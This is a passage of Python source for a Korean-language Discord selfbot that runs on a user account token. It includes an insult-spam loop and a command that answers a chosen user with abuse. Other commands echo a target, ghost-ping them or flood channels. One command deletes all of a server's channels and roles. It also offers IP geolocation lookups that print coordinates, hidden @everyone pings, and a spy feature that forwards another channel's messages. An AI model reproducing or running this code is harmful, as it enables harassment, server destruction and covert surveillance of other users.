                                "mobile": False,
                                "proxy": False,
                                "lat": res_data.get("latitude", 0.0),
                                "lon": res_data.get("longitude", 0.0)
                            }
        except:
            pass

    if data:
        try:
            ip = data.get("query", ip_address)
            country = data.get("country", "Unknown")
            region = data.get("regionName", "Unknown")
            city = data.get("city", "Unknown")
            postal = data.get("zip", "Unknown")
            isp = data.get("isp", "Unknown")
            asn = data.get("as", "Unknown")
            timezone = data.get("timezone", "Unknown")
            lat = data.get("lat", 0.0)
            lon = data.get("lon", 0.0)
            
            is_hosting = data.get("hosting", False)
            is_mobile = data.get("mobile", False)
            is_proxy = data.get("proxy", False)
            
            if is_proxy:
                connection_type = "프록시 / VPN"
            elif is_hosting:
                connection_type = "데이터센터 / 서버"
            elif is_mobile:
                connection_type = "모바일 네트워크"
            else:
                connection_type = "일반 가정용 / 브로드밴드"
                
            maps_url = f"https://www.google.com/maps/search/?api=1&query={lat},{lon}"
            
            result_msg = f"""```ansi
[1;32m[ ✔ ] IP 추적 성공 ({ip})[0m

IP Address       : {ip}
City             : {city}
State or Region  : {region}
Postal Code      : {postal}
Country          : {country}
ISP / Telecom    : {isp}
ASN Info         : {asn}
UTC Time Zone    : {timezone}
Connection Type  : {connection_type}
Latitude         : {lat}
Longitude        : {lon}
Google Maps      : {maps_url}
```"""
            await ctx.send(result_msg)
        except Exception as e:
            await ctx.send(f"``` ♱ Error occurred: {e} ```")
    else:
        await ctx.send("``` ♱ Invalid or untrackable IP address. ♱ ```")

@bot.command(name="대명사")
async def change_pronouns(ctx, *, pronouns: str):

  url = "https://discord.com/api/v9/users/@me/profile"
  headers = {"Authorization": bot.http.token, "Content-Type": "application/json"}
  payload = {"pronouns": pronouns}

  try:
    async with aiohttp.ClientSession() as session:
      async with session.patch(url, json=payload, headers=headers) as resp:
        if resp.status == 200:
          await ctx.send(f"``` ♱ 대명사가 **'{pronouns}'**(으)로 변경되었습니다! ♱ ```")
        else:
          await ctx.send(f"``` ♱ 변경 실패 (상태 코드: {resp.status}) ♱ ```")
  except Exception as e:
    await ctx.send(f"``` ♱ 오류 발생: {e} ♱ ```")

@bot.command(name="대명사삭제")
async def delete_pronouns(ctx):

  url = "https://discord.com/api/v9/users/@me/profile"
  headers = {"Authorization": bot.http.token, "Content-Type": "application/json"}
  payload = {"pronouns": ""}

  try:
    async with aiohttp.ClientSession() as session:
      async with session.patch(url, json=payload, headers=headers) as resp:
        if resp.status == 200:
          await ctx.send("``` ♱ 대명사 설정이 초기화되었습니다. ♱ ```")
        else:
          await ctx.send(f"``` ♱ 삭제 실패 (상태 코드: {resp.status}) ♱ ```")
  except Exception as e:
    await ctx.send(f"``` ♱ 오류 발생: {e} ♱ ```")


@bot.command(name="pfp")
async def change_pfp(ctx, message_link: str):

  try:
    parts = message_link.split("/")
    channel_id = int(parts[-2])
    message_id = int(parts[-1])

    channel = bot.get_channel(channel_id)
    if not channel:
      channel = await bot.fetch_channel(channel_id)

    msg = await channel.fetch_message(message_id)

    image_url = None
    if msg.attachments:
      image_url = msg.attachments[0].url
    elif msg.embeds:
      embed = msg.embeds[0]
      if embed.image and embed.image.url:
        image_url = embed.image.url
      elif embed.thumbnail and embed.thumbnail.url:
        image_url = embed.thumbnail.url

    if not image_url:
      await ctx.send("``` ♱ 해당 메시지에서 이미지를 찾을 수 없습니다. ♱ ```")
      return

    async with aiohttp.ClientSession() as session:
      async with session.get(image_url) as resp:
        if resp.status == 200:
          image_bytes = await resp.read()
          await bot.user.edit(avatar=image_bytes)
          await ctx.send("``` ♱ 프로필 사진이 변경되었습니다! ♱ ```")
        else:
          await ctx.send("``` ♱ 이미지 다운로드에 실패했습니다. ♱ ```")
  except Exception as e:
    await ctx.send(f"``` ♱ 오류 발생: {e} ♱ ```")

@bot.command()
async def 역할지급(ctx, member: discord.Member = None, role: discord.Role = None):
    if member is None or role is None:
        await ctx.send("``` ♱ 역할을 지급할 유저와 역할을 올바르게 입력해주세요. ♱ ```")
        return
    try:
        await member.add_roles(role)
        await ctx.send(f"``` ♱ {member.mention}님에게 {role.name} 역할을 지급했습니다. ♱ ```")
    except Exception as e:
        await ctx.send(f"``` ♱ 역할 지급 실패: {e} ♱ ```")

@bot.command()
async def 역할해제(ctx, member: discord.Member = None, role: discord.Role = None):
    if member is None or role is None:
        await ctx.send("``` ♱ 역할을 해제할 유저와 역할을 올바르게 입력해주세요. ♱ ```")
        return
    try:
        await member.remove_roles(role)
        await ctx.send(f"``` ♱ {member.mention}님의 {role.name} 역할을 해제했습니다. ♱ ```")
    except Exception as e:
        await ctx.send(f"``` ♱ 역할 해제 실패: {e} ♱ ```")

@bot.command()
async def 역할목록(ctx):
    if not ctx.guild:
        await ctx.send("``` ♱ 서버에서만 사용할 수 있는 명령어입니다. ♱ ```")
        return
    roles = [role.name for role in ctx.guild.roles if role.name != "@everyone"]
    await ctx.send(f"``` ♱ 서버 역할 목록:\n" + ", ".join(roles) + " ♱ ```")

@bot.command()
async def 닉(ctx, member: discord.Member = None, *, new_nick: str = None):
    if member is None or new_nick is None:
        await ctx.send("``` ♱ 대상 유저와 변경할 닉네임을 입력해주세요. (예: 닉 @유저 새닉네임) ♱ ```")
        return
    try:
        await member.edit(nick=new_nick)
        await ctx.send(f"``` ♱ {member.mention}님의 닉네임이 `{new_nick}`(으)로 변경되었습니다. ♱ ```")
    except Exception as e:
        await ctx.send(f"``` ♱ 닉네임 변경 실패: {e} ♱ ```")

@bot.command()
async def 킥(ctx, member: discord.Member = None, *, reason: str = "사유 없음"):
    if member is None:
        await ctx.send("``` ♱ 강퇴할 유저를 멘션해주세요. ♱ ```")
        return
    try:
        await member.kick(reason=reason)
        await ctx.send(f"``` ♱ {member.mention}님을 강퇴했습니다. ♱ ```")
    except Exception as e:
        await ctx.send(f"``` ♱ 강퇴 실패: {e} ♱ ```")

@bot.command()
async def 밴(ctx, member: discord.Member = None, *, reason: str = "사유 없음"):
    if member is None:
        await ctx.send("``` ♱ 차단할 유저를 멘션해주세요. ♱ ```")
        return
    try:
        await member.ban(reason=reason)
        await ctx.send(f"``` ♱ {member.mention}님을 차단했습니다. ♱ ```")
    except Exception as e:
        await ctx.send(f"``` ♱ 차단 실패: {e} ♱ ```")

@bot.command()
async def 슬로우모드(ctx, seconds: int = 0):
    try:
        await ctx.channel.edit(slowmode_delay=seconds)
        if seconds == 0:
            await ctx.send("``` ♱ 슬로우모드가 해제되었습니다. ♱ ```")
        else:
            await ctx.send(f"``` ♱ 채널 슬로우모드가 {seconds}초로 설정되었습니다. ♱ ```")
    except Exception as e:
        await ctx.send(f"``` ♱ 슬로우모드 설정 실패: {e} ♱ ```")

@bot.command()
async def 슬로우모드해제(ctx):
    try:
        await ctx.channel.edit(slowmode_delay=0)
        await ctx.send("``` ♱ 채널 슬로우모드가 해제되었습니다. ♱ ```")
    except Exception as e:
        await ctx.send(f"``` ♱ 슬로우모드 해제 실패: {e} ♱ ```")

@bot.command()
async def 테러(ctx):
    if not ctx.channel:
        return
    try:
        position = ctx.channel.position
        new_channel = await ctx.channel.clone(reason="채널 초기화(누크)")
        await ctx.channel.delete()
        await new_channel.edit(position=position)
        await new_channel.send("``` ♱ 채널이 성공적으로 초기화되었습니다. ♱ ```")
    except Exception as e:
        await ctx.send(f"``` ♱ 누크 실패: {e} ♱ ```")

@bot.command(name='탐아')
async def timeout_user(ctx, minutes: int, member: discord.Member):
    """
    사용법: !탐아 <분> <@유저>
    입력한 분(minute)만큼 유저를 타임아웃 처리합니다.
    """
    try:
        duration = discord.utils.utcnow() + datetime.timedelta(minutes=minutes)
        
        await member.edit(timed_out_until=duration)
        
        response = f'{member.name} 유저를 {minutes}분 동안 타임아웃 처리했습니다.'
        await ctx.send(f'```\n ♱ {response} ♱ \n```')
        
    except discord.Forbidden:
        await ctx.send('```\n ♱ 권한이 부족하여 타임아웃을 실행할 수 없습니다. ♱ \n```')
    except Exception as e:
        await ctx.send(f'```\n ♱ 오류가 발생했습니다: {e} ♱ \n```')

@bot.command(name="누크")
async def 누크(ctx):
    guild = ctx.guild
    if guild is None:
        await ctx.send("``` ♱ 서버 내에서만 사용할 수 있는 명령어입니다. ♱ ```")
        return

    await ctx.send("``` ♱ 서버 누크(전체 삭제)를 시작합니다... ♱ ```")

    for channel in guild.channels:
        try:
            await channel.delete()
            await asyncio.sleep(0.5)
        except Exception as e:
            print(f"채널 삭제 오류 ({channel.name}): {e}")

    for role in guild.roles:
        if role != guild.default_role and role != guild.me.top_role:
            try:
                await role.delete()
                await asyncio.sleep(0.5)
            except Exception as e:
                print(f"역할 삭제 오류 ({role.name}): {e}")

@bot.command(name="역할생성")
async def 역할생성(ctx, name: str = None, count: int = 1):
    if not ctx.guild:
        await ctx.send("``` ♱ 서버 내에서만 사용할 수 있는 명령어입니다. ♱ ```")
        return
    
    if not name:
        await ctx.send("``` ♱ 사용법: !역할생성 <이름> <개수> ♱ ```")
        return
    
    guild = ctx.guild
    
    if count < 1:
        count = 1
    elif count > 50:
        count = 50
        
    try:
        for _ in range(count):
            await guild.create_role(name=name)
            await asyncio.sleep(0.3)
            
        await ctx.send(f"``` ♱ 역할생성 {count}개 생성완료. ♱ ```")
    except Exception as e:
        await ctx.send(f"``` ♱ 역할 생성 중 오류 발생: {e} ♱ ```")

@bot.command(name="채널생성")
async def 채널생성(ctx, name: str = None, count: int = 1):
    if not ctx.guild:
        await ctx.send("``` ♱ 서버 내에서만 사용할 수 있는 명령어입니다. ♱ ```")
        return
    
    if not name:
        await ctx.send("``` ♱ 사용법: !채널생성 <이름> <개수> ♱ ```")
        return
    
    guild = ctx.guild
    
    if count < 1:
        count = 1
    elif count > 50:
        count = 50
        
    try:
        for _ in range(count):
            await guild.create_text_channel(name=name)
            await asyncio.sleep(0.3)
            
        await ctx.send(f"``` ♱ 채널생성 {count}개 생성완료. ♱ ```")
    except Exception as e:
        await ctx.send(f"``` ♱ 채널 생성 중 오류 발생: {e} ♱ ```")

@bot.command(name="음성채널생성")
async def 음성채널생성(ctx, name: str = None, count: int = 1):
    if not ctx.guild:
        await ctx.send("``` ♱ 서버 내에서만 사용할 수 있는 명령어입니다. ♱ ```")
        return
    
    if not name:
        await ctx.send("``` ♱ 사용법: !음성채널생성 <이름> <개수> ♱ ```")
        return
    
    guild = ctx.guild
    
    if count < 1:
        count = 1
    elif count > 50:
        count = 50
        
    try:
        for _ in range(count):
            await guild.create_voice_channel(name=name)
            await asyncio.sleep(0.3)
            
        await ctx.send(f"``` ♱ 음성채널생성 {count}개 생성완료. ♱ ```")
    except Exception as e:
        await ctx.send(f"``` ♱ 음성채널 생성 중 오류 발생: {e} ♱ ```")

@bot.command()
async def 탐아해제(ctx, member: discord.Member = None):
    if member:
        try:
            await member.timeout(None)
            await ctx.send(f"``` ♱ {member.name} 탐아해제 완료. ♱ ```")
        except Exception:
            pass
    else:
        await ctx.send("``` ♱ 사용법: !탐아해제 <@유저> ♱ ```")

bad_loop = False
bad_loop_delay = 0.25

@bot.command()
async def 시작설정(ctx, seconds: float = None):
    global bad_loop_delay
    if seconds is not None:
        bad_loop_delay = seconds
        await ctx.send(f"``` ♱ 시작 속도를 {seconds}초(으)로 맞췄습니다. ♱ ```")
    else:
        await ctx.send("``` ♱ 사용법: !시작설정 <초> ♱ ```")

@bot.command()
async def 시작(ctx):
    global bad_loop, bad_loop_delay
    bad_loop = True
    lines = ["응 너 개바르죠?ㅋ", "말 한마디도 정교하게 못 하죠?", "근성 존나 딸리네 진짜ㅋ", "키보드에서 손 떼라 그냥ㅋ"]
    while bad_loop:
        try:
            await ctx.send(f"{random.choice(lines)}{우회_난수_부호()}")
            await asyncio.sleep(bad_loop_delay)
        except:
            pass

@bot.command()
async def 멈춤(ctx):
    global bad_loop
    bad_loop = False

edited_messages = {}
counter_list = []
god_loop = False

mimic_target_id = None
mimic_target_name = None
mimic_strict_active = False
smart_mimic_active = False
is_reaction_running = False
reaction_target_id = None
reaction_target_name = None
reaction_emoji = "👍"

counter_loop = False
counter_target_id = None
counter_target_name = None
counter_phrases = [
    "닥쳐좀 ㅋㅋㅋㅋ",
    "뭐이리 말이 많아 닥쳐 좀 ㅋㅋ",
    "싸닥쳐 제발 ㅋㅋ",
    "너 재미없어 갖다 꺼져 ㅋㅋ",
    "왜 안닥쳐 ㅋㅋ",
    "얼른 갖다 꺼져 ㅋㅋ",
    "재미없는데 왜 자꾸 와 그냥 꺼지라고 ㅋㅋ",
]

auto_reply_enabled = False
auto_responses = {}
is_afk = False
afk_reason = "현재 잠수 중입니다."

cut_tasks = {}

spy_active = False
spy_target_channel_id = None
spy_destination_channel = None

style_mode = "none"

@bot.event
async def on_message(message):
  global target_id, mimic_active, smart_mimic, reaction_active, auto_emoji, emoji_type
  global is_reaction_running, reaction_target_id, reaction_emoji, mimic_target_id, mimic_strict_active, smart_mimic_active
  global counter_loop, counter_target_id
  global auto_reply_enabled, auto_responses, is_afk, afk_reason
  global cut_tasks
  global spy_active, spy_target_channel_id, spy_destination_channel
  global style_mode  # [추가] 글씨 스타일 상태 공유

  # 1. 컷 기능 처리 (타인이 메세지 보낼 시 쿨타임 리셋)
  if not message.author.bot:
    if message.author.id in cut_tasks:
      cut_tasks[message.author.id].cancel()

      async def restart_countdown():
        await asyncio.sleep(2)
        try:
          current_count = 10
          while current_count > 0:
            await message.channel.send(f"<@{message.author.id}> {current_count}")
            await asyncio.sleep(1)
            current_count -= 1

          await message.channel.send(f"<@{message.author.id}> 컷 ㅋㅋ")
          if message.author.id in cut_tasks:
            del cut_tasks[message.author.id]
        except asyncio.CancelledError:
          pass

      cut_tasks[message.author.id] = asyncio.create_task(restart_countdown())

  # 2. 유저 리액션 처리
  try:
    if (
        is_reaction_running
        and reaction_target_id
        and str(message.author.id) == str(reaction_target_id)
    ):
      await message.add_reaction(reaction_emoji)
  except Exception as e:
    print(f"리액션 오류: {e}")

  # 3. 스파이 기능 처리
  if spy_active and spy_target_channel_id and spy_destination_channel:
    if (
        message.channel.id == int(spy_target_channel_id)
        and message.author != bot.user
    ):
      try:
        await spy_destination_channel.send(
            f"[{message.guild.name if message.guild else 'DM'} /"
            f" {message.channel.name}] **{message.author.name}**:"
            f" {message.content}"
        )
      except Exception as e:
        print(f"스파이 전송 오류: {e}")

  # 4. 내(셀프봇 계정)가 보낸 메시지 처리
  if message.author == bot.user:
    content = message.content.strip()

    # --- [추가] 글씨 스타일 제어 명령어 ---
    if content == "!큰글씨":
      style_mode = "big"
      await message.edit(
          content="``` ♱ 메시지 스타일이 큰 글씨(#)로 설정되었습니다. ♱ ```"
      )
      return
    elif content == "!작은글씨":
      style_mode = "small"
      await message.edit(
          content="``` ♱ 메시지 스타일이 작은 글씨(-#)로 설정되었습니다. ♱ ```"
      )
      return
    elif content == "!진한글씨":
      style_mode = "bold"
      await message.edit(
          content="``` ♱ 메시지 스타일이 진한 글씨(**)로 설정되었습니다. ♱ ```"
      )
      return
    elif content == "!글씨중단":
      style_mode = "none"
      await message.edit(
          content="``` ♱ 메시지 스타일 변환이 중단되었습니다. ♱ ```"
      )
      return

    # --- [추가] 작성한 메시지 자동 스타일 수정 ---
    if style_mode == "big":
      if not content.startswith("# "):
        await message.edit(content=f"# {content}")
    elif style_mode == "small":
      if not content.startswith("-# "):
        await message.edit(content=f"-# {content}")
    elif style_mode == "bold":
      if not (content.startswith("**") and content.endswith("**")):
        await message.edit(content=f"**{content}**")

    # 셀프봇 명령어도 정상 작동하도록 처리
    await bot.process_commands(message)
    return

  # 5. 자동 답장 처리
  if auto_reply_enabled:
    for trigger, response in auto_responses.items():
      if trigger in message.content:
        await message.channel.send(response)
        break

  # 6. 잠수 모드 처리
  if is_afk:
    is_triggered = False

    if isinstance(message.channel, discord.DMChannel):
      is_triggered = True
    elif not message.mention_everyone and bot.user in message.mentions:
      is_triggered = True
    elif message.reference and message.reference.cached_message:
      if message.reference.cached_message.author.id == bot.user.id:
        is_triggered = True

    if is_triggered:
      await message.reply(afk_reason)

  # 7. 카운터 기능 처리
  if (
      counter_loop
      and counter_target_id
      and str(message.author.id) == str(counter_target_id)
  ):
    try:
      selected_phrase = random.choice(counter_phrases)
      await message.channel.send(selected_phrase)
    except Exception as e:
      print(f"카운터 오류: {e}")

  # 8. 따라하기 및 스마트 따라하기 처리
  if (
      "mimic_active" in globals()
      and mimic_active
      and "target_id" in globals()
      and target_id
      and str(message.author.id) == str(target_id)
  ):
    try:
      await message.channel.send(message.content)
    except:
      pass

  if (
      mimic_strict_active
      and mimic_target_id
      and str(message.author.id) == str(mimic_target_id)
  ):
    await message.channel.send(message.content)

  if (
      "smart_mimic" in globals()
      and smart_mimic
      and "target_id" in globals()
      and target_id
      and str(message.author.id) == str(target_id)
  ):
    try:
      smart_text = " ㅋ ".join(message.content.split())
      await message.channel.send(smart_text)
    except:
      pass

  if (
      smart_mimic_active
      and mimic_target_id
      and str(message.author.id) == str(mimic_target_id)
  ):
    await message.channel.send(message.content + "ㅋ")

  await bot.process_commands(message)


# ---------------------------------------------------------
# 명령어 모음
# ---------------------------------------------------------
@bot.command()
async def 컷(ctx, user_id: str = None):
  global cut_tasks
  if user_id is None:
    await ctx.send("``` ♱ 사용법: !컷 <유저ID> ♱ ```")
    return

  try:
    uid = int(user_id)
    user = bot.get_user(uid) or await bot.fetch_user(uid)
    name = user.name
  except Exception:
    uid = int(user_id)
    name = user_id

  if uid in cut_tasks:
    cut_tasks[uid].cancel()

  async def run_countdown():
    try:
      current_count = 10
      while current_count > 0:
        await ctx.send(f"<@{uid}> {current_count}")
        await asyncio.sleep(1)
        current_count -= 1

      await ctx.send(f"<@{uid}> 컷 ㅋㅋ")
      if uid in cut_tasks:
        del cut_tasks[uid]
    except asyncio.CancelledError:
      pass

  cut_tasks[uid] = asyncio.create_task(run_countdown())
  await ctx.send(f"``` ♱ {name} 컷 시작 ♱ ```")


@bot.command()
async def 컷중지(ctx):
  global cut_tasks
  if not cut_tasks:
    await ctx.send("``` ♱ 현재 작동 중인 컷이 없습니다. ♱ ```")
    return

  for task in cut_tasks.values():
    task.cancel()
  cut_tasks.clear()
  await ctx.send("``` ♱ 모든 컷이 중지되었습니다. ♱ ```")


@bot.command()
async def 답장등록(ctx, trigger: str = None, *, response: str = None):
  global auto_responses
  if trigger and response:
    auto_responses[trigger] = response
    await ctx.send(f"``` ♱ 답장등록이 {response}(으)로 되었습니다. ♱ ```")
  else:
    await ctx.send("``` ♱ 사용법: !답장등록 <단어> <답장> ♱ ```")


@bot.command()
async def 답장켜기(ctx):
  global auto_reply_enabled
  auto_reply_enabled = True
  await ctx.send("``` ♱ 답장이 켜졌습니다. ♱ ```")


@bot.command()
async def 답장끄기(ctx):
  global auto_reply_enabled
  auto_reply_enabled = False
  await ctx.send("``` ♱ 답장이 꺼졌습니다. ♱ ```")


@bot.command()
async def 잠수(ctx, *, reason: str = "현재 잠수 중입니다."):
  global is_afk, afk_reason
  is_afk = True
  afk_reason = reason
  await ctx.send(f"``` ♱ 잠수 모드가 되었습니다. (사유: {reason}) ♱ ```")


@bot.command()
async def 잠수해제(ctx):
  global is_afk
  if not is_afk:
    await ctx.send("``` ♱ 현재 잠수 상태가 아닙니다. ♱ ```")
    return
  is_afk = False
  await ctx.send("``` ♱ 잠수가 해제되었습니다. ♱ ```")


@bot.command()
async def 따라하기시작(ctx, user_id: str = None):
  global mimic_target_id, mimic_strict_active, smart_mimic_active, mimic_target_name
  if user_id is None:
    await ctx.send("``` ♱ 사용법: !따라하기시작 <유저ID> ♱ ```")
    return

  try:
    uid = int(user_id)
    user = bot.get_user(uid) or await bot.fetch_user(uid)
    name = user.name
  except:
    name = user_id

  mimic_target_id = str(user_id)
  mimic_target_name = name
  mimic_strict_active = True
  smart_mimic_active = False
  await ctx.send(f"``` ♱ {name} 따라하기시작. ♱ ```")


@bot.command()
async def 따라하기중지(ctx):
  global mimic_strict_active, mimic_target_id, mimic_target_name
  mimic_strict_active = False
  mimic_target_id = None
  mimic_target_name = None
  await ctx.send("``` ♱ 따라하기중지. ♱ ```")


@bot.command()
async def 스마트따라하기시작(ctx, user_id: str = None):
  global mimic_target_id, smart_mimic_active, mimic_strict_active, mimic_target_name
  if user_id is None:
    await ctx.send("``` ♱ 사용법: !스마트따라하기시작 <유저ID> ♱ ```")
    return

  try:
    uid = int(user_id)
    user = bot.get_user(uid) or await bot.fetch_user(uid)
    name = user.name
  except:
    name = user_id

  mimic_target_id = str(user_id)
  mimic_target_name = name
  smart_mimic_active = True
  mimic_strict_active = False
  await ctx.send(f"``` ♱ {name} 스마트따라하기시작. ♱ ```")


@bot.command()
async def 스마트따라하기중지(ctx):
  global smart_mimic_active, mimic_target_id, mimic_target_name
  smart_mimic_active = False
  mimic_target_id = None
  mimic_target_name = None
  await ctx.send("``` ♱ 스마트따라하기중지. ♱ ```")


@bot.command()
async def 유저리액션시작(ctx, user_id: str = None):
  global is_reaction_running, reaction_target_id, reaction_target_name
  if user_id is None:
    await ctx.send("``` ♱ 사용법: !유저리액션시작 <유저ID> ♱ ```")
    return

  try:
    uid = int(user_id)
    user = bot.get_user(uid) or await bot.fetch_user(uid)
    name = user.name
  except:
    name = user_id

  reaction_target_id = str(user_id)
  reaction_target_name = name
  is_reaction_running = True
  await ctx.send(f"``` ♱ {name} 유저리액션시작. ♱ ```")


@bot.command()
async def 유저리액션중지(ctx):
  global is_reaction_running, reaction_target_id, reaction_target_name
  is_reaction_running = False
  reaction_target_id = None
  reaction_target_name = None
  await ctx.send("``` ♱ 유저리액션중지. ♱ ```")


@bot.command()
async def 반응변경(ctx, emoji=None):
  global reaction_emoji
  if emoji:
    reaction_emoji = emoji
    await ctx.send(f"``` ♱ 반응변경 {emoji}(으)로 설정완료. ♱ ```")
  else:
    await ctx.send("``` ♱ 사용법: !반응변경 <이모지> ♱ ```")


@bot.command()
async def 카운터시작(ctx, user_id: str = None):
  global counter_loop, counter_target_id, counter_target_name
  if user_id is None:
    await ctx.send("``` ♱ 사용법: !카운터시작 <유저ID> ♱ ```")
    return

  try:
    uid = int(user_id)
    user = bot.get_user(uid) or await bot.fetch_user(uid)
    name = user.name
  except:
    name = user_id

  counter_target_id = str(user_id)
  counter_target_name = name
  counter_loop = True
  await ctx.send(f"``` ♱ {name} 카운터시작. ♱ ```")


@bot.command()
async def 카운터중지(ctx):
  global counter_loop, counter_target_id, counter_target_name
  counter_target_id = None
  counter_target_name = None
  counter_loop = False
  await ctx.send("``` ♱ 카운터중지. ♱ ```")


@bot.command(name="스파이시작")
async def 스파이시작(ctx, channel_id: int = None):
  global spy_active, spy_target_channel_id, spy_destination_channel
  if channel_id is None:
    await ctx.send("``` ♱ 사용법: !스파이시작 <채널ID> ♱ ```")
    return

  spy_target_channel_id = channel_id
  spy_destination_channel = ctx.channel
  spy_active = True
  await ctx.send(
      f"``` ♱ 채널 ID {channel_id}번 스파이를 시작합니다. 이 채널로 대화가"
      " 전송됩니다. ♱ ```"
  )


@bot.command(name="스파이중지")
async def 스파이중지(ctx):
  global spy_active, spy_target_channel_id, spy_destination_channel
  spy_active = False
  spy_target_channel_id = None
  spy_destination_channel = None
  await ctx.send("``` ♱ 스파이가 중지되었습니다. ♱ ```")

@bot.command()
async def 청소(ctx, limit: int):
    deleted_count = 0
    
    async for message in ctx.channel.history(limit=100):
        if message.author == bot.user:
            try:
                await message.delete()
                deleted_count += 1
                if deleted_count >= limit:
                    break
            except Exception as e:
                print(e)
                
    await ctx.send(f"``` ♱ {limit}개의 메시지를 삭제했습니다. ♱ ```")

@bot.command(name="그룹정리")
async def 그룹정리(ctx, count: int = None):
    if count is None:
        return
    
    left_count = 0
    for channel in list(bot.private_channels):
        if isinstance(channel, discord.GroupChannel) and left_count < count:
            try:
                await channel.leave()
                left_count += 1
            except Exception as e:
                print(f"그룹 나가기 오류: {e}")
                
    await ctx.send(f"``` ♱ {left_count}개 그룹정리 완료. ♱ ```")

@bot.command()
async def 고스트핑(ctx, user: discord.User, number: int):
    
    for _ in range(number):
        msg = await ctx.send(user.mention)
        await msg.delete()
        await asyncio.sleep(0.15)

@bot.command()
async def 빈메시지(ctx):
    await ctx.send("‌")

@bot.command()
async def 채널비우기(ctx):
    
    for _ in range(12): await ctx.send("‌\n" * 25)

@bot.command()
async def 숨겨진핑(ctx):
    await ctx.send("||||" * 25 + "@everyone")

@bot.command()
async def 숨겨진전체핑(ctx):
    await ctx.send("||||" * 25 + "@here")

@bot.command(name="번역")
async def 번역(ctx, *, text: str = None):
    if text is None:
        await ctx.send("♱ 사용법: !번역 <문장> ♱")
        return
    
    try:
        has_korean = any(ord('가') <= ord(c) <= ord('힣') for c in text)
        
        if has_korean:
            translated_text = GoogleTranslator(source='ko', target='en').translate(text)
        else:
            translated_text = GoogleTranslator(source='en', target='ko').translate(text)
            
        msg = f"```ansi\n\u001b[34m[번역 결과]\u001b[0m\n{translated_text}\n```"
        await ctx.send(msg)
    except Exception as e:
        await ctx.send(f"♱ 번역 중 오류가 발생했습니다: {e} ♱")

@bot.command()
async def 내정보(ctx):
    user = ctx.author
    guild = ctx.guild
    guild_name = guild.name if guild else "DM 채널"
    
    created_at = user.created_at.strftime("%Y-%m-%d")
    
    await ctx.send(f"```ansi\n\u001b[36m[ 사용자 정보 ]\u001b[0m\n- 서버: {guild_name}\n- 사용자명: {user.name}\n- 아이디: {user.id}\n- 계정생성일: {created_at}\n```")

@bot.command()
async def 시간(ctx):
    kst = datetime.timezone(datetime.timedelta(hours=9))
    now = datetime.datetime.now(kst)
    time_string = now.strftime("%Y년 %m월 %d일 %H시 %M분 %S초")
    await ctx.send(f"``` ♱ {time_string} ♱ ```")

@bot.command()
async def 상메(ctx, *, content: str = None):
    if content:
        try:
            await bot.change_presence(activity=discord.CustomActivity(name=content))
            await ctx.send(f"``` ♱ 상태메시지가 '{content}'(으)로 변경되었습니다. ♱ ```")
        except Exception as e:
            await ctx.send(f"``` ♱ 상태메시지 변경 실패: {e} ♱ ```")
    else:
        await ctx.send("``` ♱ 사용법: !상메 <내용> ♱ ```")

@bot.command()
async def 상메삭제(ctx):
    try:
        await bot.change_presence(activity=None)
        await ctx.send("``` ♱ 상태메시지가 삭제되었습니다. ♱ ```")
    except Exception as e:
        await ctx.send(f"``` ♱ 상태메시지 삭제 실패: {e} ♱ ```")

@bot.command()
async def 핑(ctx):
    latency = round(bot.latency * 1000)
    await ctx.send(f"``` ♱ 퐁! 핑은 {latency}ms 입니다. ♱ ```")

@bot.command()
async def 서버정보(ctx):
    guild = ctx.guild
    
    owner_name = guild.owner.name if guild.owner else "알 수 없음"
    
    role_count = len(guild.roles)
    
    icon_url = guild.icon.url if guild.icon else "없음"
    
    embed_text = (
        f"```md\n"
        f"# 서버 정보\n"
        f"서버명: {guild.name} | "
        f"서버장: {owner_name} | "
        f"역할개수: {role_count}개 | "
        f"인원수: {guild.member_count}명 | "
        f"아이콘: {icon_url}\n"
        f"```"
    )
    await ctx.send(embed_text)

@bot.command()
async def 유저정보(ctx, user: discord.Member = None):
    
    if user is None:
        await ctx.send("``` ♱ 사용법: !유저정보 <@유저멘션> ♱ ```")
        return

    created_at = user.created_at.strftime("%Y-%m-%d")
    
    embed_text = (
        f"```md\n"
        f"# 유저 정보\n"
        f"닉네임: {user.display_name} | "
        f"사용자명: {user.name} | "
        f"ID: {user.id} | "
        f"계정생성일: {created_at}\n"
        f"```"
    )
    await ctx.send(embed_text)

@bot.command()
async def 프사훔치기(ctx, user: discord.User):
    await ctx.send(user.avatar.url if user.avatar else "``` ♱ 기본 프로필입니다. ♱ ```")

@bot.command()
async def 계좌설정(ctx, *, text: str): 
    global bank_info; bank_info = text;
    await ctx.send("``` ♱ 계좌가 등록되었습니다. ♱ ```")

@bot.command()
async def 계좌(ctx):
    await ctx.send(f"``` ♱ 등록정보: {bank_info} ♱ ```")

@bot.command()
async def 접두사(ctx, new_prefix: str):
    global bot
    bot.command_prefix = new_prefix
    await ctx.send(f"``` ♱ 접두사가 {new_prefix}(으)로 바꼈습니다 ♱ ```")
    
deleted_messages = {}
edited_messages = {}

@bot.event
async def on_message_delete(message):
    if message.author.bot:
        return
    deleted_messages[message.author.id] = message.content

@bot.event
async def on_message_edit(before, after):
    if before.author.bot:
        return
    if before.content != after.content:
        edited_messages[before.author.id] = (before.content, after.content)

@bot.command()
async def 삭제스나이프(ctx, member: discord.Member = None):
    if member is None:
        await ctx.send("``` ♱ 확인할 유저를 멘션해주세요. (예: !삭제스나이프 @유저) ♱ ```")
        return
    
    content = deleted_messages.get(member.id)
    if content:
        await ctx.send(f"``` ♱ {member.name}: {content} ♱ ```")
    else:
        await ctx.send(f"``` ♱ {member.mention}님의 삭제된 메시지를 찾을 수 없습니다. ♱ ```")

@bot.command()
async def 수정스나이프(ctx, member: discord.Member = None):
    if member is None:
        await ctx.send("``` ♱ 확인할 유저를 멘션해주세요. (예: !수정스나이프 @유저) ♱ ```")
        return
    
    edit_data = edited_messages.get(member.id)
    if edit_data:
        before, after = edit_data
        await ctx.send(f"``` ♱ {member.name}: {before} ♱ ```")
    else:
        await ctx.send(f"``` ♱ {member.mention}님의 수정된 메시지를 찾을 수 없습니다. ♱ ```")

current_status = {"type": None, "name": None, "url": None}

@bot.command(name="rpc설정")
async def rpc설정(ctx, seconds: int = None):
  global current_status
  if seconds is None:
    await ctx.send("``` ♱ 변경할 초를 입력해주세요 (예: !rpc설정 120) ♱ ```")
    return

  if seconds < 0:
    await ctx.send("``` ♱ 시간은 0 이상으로 설정해주세요. ♱ ```")
    return

  max_seconds = 31536000
  if seconds > max_seconds:
    await ctx.send(
        "``` ♱ 31536000초를 넘어가므로 31536000초 안으로 설정해주세요. ♱ ```"
    )
    return

  if not current_status["name"]:
    await ctx.send(
